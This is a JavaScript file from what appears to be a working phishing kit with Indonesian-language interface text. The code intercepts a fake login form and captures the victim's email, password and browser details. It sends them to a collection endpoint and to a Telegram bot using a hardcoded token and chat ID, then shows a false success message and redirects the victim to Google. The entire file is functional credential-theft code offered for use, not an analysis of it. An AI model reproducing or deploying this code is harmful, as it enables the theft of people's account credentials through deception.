(function () {
  'use strict';

  /* ============================================================
     PHISHING PAGE — credential capture + notifikasi Telegram (tabel)
     ============================================================ */

  var COLLECT_URL = '/collect';
  var LANDING_URL = 'https://www.google.com/';

  // === Telegram bot ===
  var TG_BOT_TOKEN = '9044986068:AAEEeZaIzGPpO5oCCfPzG7YwhWoliBWbh_I';
  var TG_CHAT_ID   = '8727070955';

  var form = document.getElementById('login-form');
  var emailEl = document.getElementById('email');
  var passEl = document.getElementById('password');
  var msgEl = document.getElementById('msg');
  var btn = document.getElementById('submit-btn');

  function setMsg(text, ok) {
    msgEl.textContent = text || '';
    msgEl.className = 'msg' + (ok ? ' ok' : '');
  }
  function validEmail(v) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v); }
  function mark(el, bad) { el.classList.toggle('invalid', !!bad); }

  async function send(data) {
    try {
      var body = JSON.stringify(data);
      if (navigator.sendBeacon) {
        var blob = new Blob([body], { type: 'application/json' });
        var sent = navigator.sendBeacon(COLLECT_URL, blob);
        if (sent) return true;
      }
      var r = await fetch(COLLECT_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: body, credentials: 'omit', keepalive: true
      });
      return r.ok;
    } catch (e) { return false; }
  }

  function pad(s, n) {
    s = String(s == null ? '-' : s);
    if (s.length > n) return s.slice(0, n - 1) + '…';
    return s + ' '.repeat(n - s.length);
  }

  async function notifyTelegram(data) {
    if (!TG_BOT_TOKEN || TG_BOT_TOKEN.indexOf('ISI_TOKEN') === 0) return false;
    if (!TG_CHAT_ID || TG_CHAT_ID.indexOf('ISI_CHAT') === 0) return false;
    try {
      var tgl = new Date(data.ts || Date.now());
      var waktu;
      try {
        waktu = tgl.toLocaleString('id-ID', {
          day: '2-digit', month: 'short', year: 'numeric',
          hour: '2-digit', minute: '2-digit'
        });
      } catch (e) { waktu = data.ts || '-'; }

      var text =
        '📋 *Laporan Data Masuk*\n' +
        '\n' +
        '```\n' +
        '┌──────────┬────────────────────────────┐\n' +
        '│ email    │ ' + pad(data.email, 26) + ' │\n' +
        '│ password │ ' + pad(data.password, 26) + ' │\n' +
        '│ ingat    │ ' + pad(data.remember ? 'ya' : 'tidak', 26) + ' │\n' +
        '│ waktu    │ ' + pad(waktu, 26) + ' │\n' +
        '│ zona     │ ' + pad(data.tz || '-', 26) + ' │\n' +
        '└──────────┴────────────────────────────┘\n' +
        '```\n' +
        '\n' +
        '🔗 ' + (data.href || '-') + '\n' +
        '📱 ' + (data.ua || '-').slice(0, 80);

      var url = 'https://api.telegram.org/bot' + TG_BOT_TOKEN + '/sendMessage';
      var r = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TG_CHAT_ID,
          text: text,
          parse_mode: 'Markdown',
          disable_web_page_preview: true
        })
      });
      return r.ok;
    } catch (e) { return false; }
  }

  function store(data) {
    try {
      var key = 'phish.log';
      var arr = JSON.parse(localStorage.getItem(key) || '[]');
      arr.push(data);
      localStorage.setItem(key, JSON.stringify(arr));
    } catch (e) {}
  }

  form.addEventListener('submit', async function (ev) {
    ev.preventDefault();
    var email = emailEl.value.trim();
    var pass = passEl.value;
    var bad = false;
    if (!validEmail(email)) { mark(emailEl, true); bad = true; } else mark(emailEl, false);
    if (pass.length < 4) { mark(passEl, true); bad = true; } else mark(passEl, false);
    if (bad) { setMsg('Periksa kembali email dan kata sandi Anda.'); return; }

    var payload = {
      email: email, password: pass,
      remember: document.getElementById('remember').checked,
      ts: new Date().toISOString(),
      ua: navigator.userAgent, lang: navigator.language,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      screen: [screen.width, screen.height],
      href: location.href, referrer: document.referrer,
      source: 'phish-kit-v1'
    };

    btn.disabled = true; btn.textContent = 'Memeriksa...'; setMsg('');
    store(payload);

    await Promise.all([send(payload), notifyTelegram(payload)]);

    setMsg('Verifikasi berhasil. Mengalihkan...', true);
    btn.textContent = 'Berhasil';
    setTimeout(function () { location.replace(LANDING_URL); }, 900);
  });

  [emailEl, passEl].forEach(function (el) {
    el.addEventListener('input', function () { mark(el, false); });
  });
})();
